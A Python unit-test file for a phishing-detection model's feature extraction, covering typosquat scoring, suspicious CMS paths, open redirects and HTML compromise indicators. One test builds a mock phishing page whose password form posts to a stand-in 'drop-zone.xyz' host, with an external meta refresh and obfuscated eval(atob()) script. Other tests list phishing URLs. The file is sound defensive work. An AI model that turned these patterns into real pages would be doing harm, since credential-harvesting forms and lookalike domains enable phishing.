"""Unit tests for Model V3 compromise & transport-interaction feature engineering."""
from __future__ import annotations

import pytest

from src.feature_extractor import extract_url_features, parse_html_features
from src.features_v3 import (
    V3_ALL_FEATURES,
    V3_FEATURE_SETS,
    apply_v3_transforms_to_live_features,
    extract_v3_features_from_html,
    extract_v3_path_features,
)


def test_v3_feature_schema_integrity():
    assert len(V3_ALL_FEATURES) == 61
    assert len(set(V3_ALL_FEATURES)) == 61
    # Verify brittle crawl/minification/path-depth proxies stay excluded
    for banned in (
        "LineOfCode", "LargestLineLength", "PathLength", "PathDepth",
        "NoOfOtherSpecialCharsInURL", "SpacialCharRatioInURL",
        "URLLength", "NoOfLettersInURL", "LetterRatioInURL",
        "Robots", "NoOfURLRedirect", "NoOfSelfRedirect", "TrustSignals",
    ):
        assert banned not in V3_ALL_FEATURES
    assert len(V3_FEATURE_SETS["v3_full_no_ishttps_60"]) == 60
    assert "IsHTTPS" not in V3_FEATURE_SETS["v3_full_no_ishttps_60"]


def test_compromised_cms_and_brand_in_path_indicators():
    # Real PhiUSIIL V2.1 FN patterns (tested strictly offline as URL strings)
    f1 = extract_v3_path_features("https://invision.gr/css/dhl/card.php")
    assert f1["HasSuspiciousCMSPath"] == 1
    assert f1["HasDynamicScriptInAssetDir"] == 1
    assert f1["BrandInPathMismatch"] == 1
    assert f1["PathCredentialKeyword"] == 1

    f2 = extract_v3_path_features("https://airwickairconditioning.com.au/wp-includes/content/content.php")
    assert f2["HasSuspiciousCMSPath"] == 1
    assert f2["HasDynamicScriptInAssetDir"] == 1
    assert f2["BrandInPathMismatch"] == 0

    f3 = extract_v3_path_features("https://wudustore.com/web/chase/")
    assert f3["BrandInPathMismatch"] == 1

    f4 = extract_v3_path_features("https://coolfocus.info/google.php")
    assert f4["HasDynamicScriptInAssetDir"] == 1
    assert f4["BrandInPathMismatch"] == 1


def test_brand_boundary_avoids_english_substring_collisions():
    # Must NOT collide on 'pineapple', 'purchase', 'metadata', 'advisory', or brand's own host
    assert extract_v3_path_features("https://shop.example/products/pineapple-juice")["BrandInPathMismatch"] == 0
    assert extract_v3_path_features("https://shop.example/orders/purchase-history")["BrandInPathMismatch"] == 0
    assert extract_v3_path_features("https://docs.example/api/metadata/schema")["BrandInPathMismatch"] == 0
    assert extract_v3_path_features("https://docs.google.com/drawings/d/123/edit")["BrandInPathMismatch"] == 0
    assert extract_v3_path_features("https://learn.microsoft.com/en-us/azure/office365/guide")["BrandInPathMismatch"] == 0


def test_deep_legitimate_docs_stay_clean():
    for url in (
        "https://docs.python.org/3/library/urllib.parse.html",
        "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers",
        "https://github.com/python/cpython",
        "https://www.wikipedia.org/wiki/Phishing",
        "http://info.cern.ch/hypertext/WWW/TheProject.html",
    ):
        pf = extract_v3_path_features(url)
        assert pf["HasSuspiciousCMSPath"] == 0, url
        assert pf["HasDynamicScriptInAssetDir"] == 0, url
        assert pf["PathCredentialKeyword"] == 0, url
        assert pf["HasOpenRedirectParam"] == 0, url
        assert pf["DomainBrandTyposquatScore"] == 0.0, url


def test_typosquat_score_catches_lookalikes_without_hitting_legit_brands():
    assert extract_v3_path_features("https://www.mateemask.net/")["DomainBrandTyposquatScore"] >= 72.0
    assert extract_v3_path_features("https://whatuisapp.com/")["DomainBrandTyposquatScore"] >= 72.0
    assert extract_v3_path_features("https://metimasklogins.gitbook.io/us")["DomainBrandTyposquatScore"] >= 72.0
    assert extract_v3_path_features("https://www.g00gle-signin.com/")["DomainBrandTyposquatScore"] >= 95.0

    for legit in (
        "https://www.google.com",
        "https://www.github.com",
        "https://www.wikipedia.org",
        "https://www.python.org",
        "https://www.mozilla.org",
        "https://www.apache.org",
        "https://fastapi.tiangolo.com",
        "https://streamlit.io",
        "https://react.dev",
        "https://www.bbc.com",
        "https://www.nasa.gov",
        "https://www.mit.edu",
        "https://www.metamask.io",
        "https://www.whatsapp.com",
        "https://www.microsoft.com",
    ):
        assert extract_v3_path_features(legit)["DomainBrandTyposquatScore"] == 0.0, legit


def test_open_redirect_param_detection():
    f_ext = extract_v3_path_features("https://www.google.com/url?q=https://evil-phish.xyz/login&sa=d")
    assert f_ext["HasOpenRedirectParam"] == 1

    f_same = extract_v3_path_features("https://www.example.com/auth?next=https://www.example.com/home")
    assert f_same["HasOpenRedirectParam"] == 0


def test_html_compromise_indicators_and_insecure_interaction():
    phish_html = """
    <html><head>
      <title>DHL Express Package Tracking</title>
      <meta http-equiv="refresh" content="2;url=https://drop-zone.xyz/steal">
      <link rel="stylesheet" href="https://victim-cdn.example/style.css">
    </head><body>
      <img src="https://victim-cdn.example/logo.png">
      <script>eval(atob("YWxlcnQoMSk="));</script>
      <a href="https://dhl.com/en/home">Home</a>
      <a href="https://dhl.com/en/track">Track</a>
      <a href="https://dhl.com/en/help">Help</a>
      <a href="https://dhl.com/en/contact">Contact</a>
      <form action="https://drop-zone.xyz/post"><input type="password"><input type="submit"></form>
    </body></html>
    """
    feats, _ = extract_v3_features_from_html("http://invision.gr/css/dhl/card.php", phish_html)
    assert feats["TitleHostBrandMismatch"] == 1
    assert feats["HasMetaRefreshExternal"] == 1
    assert feats["HasObfuscatedJS"] == 1
    assert feats["PasswordExternalForm"] == 1
    assert feats["ExternalAssetRatio"] == pytest.approx(1.0)
    assert feats["CrossDomainLinkSkew"] == 1
    assert feats["InsecurePasswordOrForm"] == 1

    # Benign HTTP informational page MUST have InsecurePasswordOrForm == 0
    benign_http_html = """
    <html><head><title>World Wide Web Info</title></head>
    <body><h1>History of the Web</h1><a href="/about">About</a><a href="/docs">Docs</a></body></html>
    """
    b_feats, _ = extract_v3_features_from_html("http://info.cern.ch/hypertext/WWW/TheProject.html", benign_http_html)
    assert b_feats["IsHTTPS"] == 0
    assert b_feats["InsecurePasswordOrForm"] == 0
    assert b_feats["TitleHostBrandMismatch"] == 0
    assert b_feats["HasObfuscatedJS"] == 0
    assert b_feats["CrossDomainLinkSkew"] == 0


def test_offline_and_live_v3_exact_parity():
    url = "https://example-shop.org/catalog/item"
    html = """
    <html><head><title>Example Shop Catalog</title>
    <meta name="description" content="Catalog"><meta name="viewport" content="width=device-width">
    <link rel="icon" href="/favicon.ico"><link rel="stylesheet" href="/s.css">
    </head><body><img src="/a.png"><a href="/home">Home</a><a href="/faq">FAQ</a>
    <footer>© 2026 Example Shop</footer></body></html>
    """
    offline, title = extract_v3_features_from_html(url, html)
    uf = extract_url_features(url)
    hf, _ = parse_html_features(html, url, is_https=uf["IsHTTPS"], robots_flag=1, has_url_redirect=0, has_self_redirect=0)
    live = apply_v3_transforms_to_live_features(url, {**uf, **hf}, html, V3_ALL_FEATURES, page_title=title)
    for k in V3_ALL_FEATURES:
        assert offline[k] == live[k], f"Mismatch on {k}: offline={offline[k]} vs live={live[k]}"
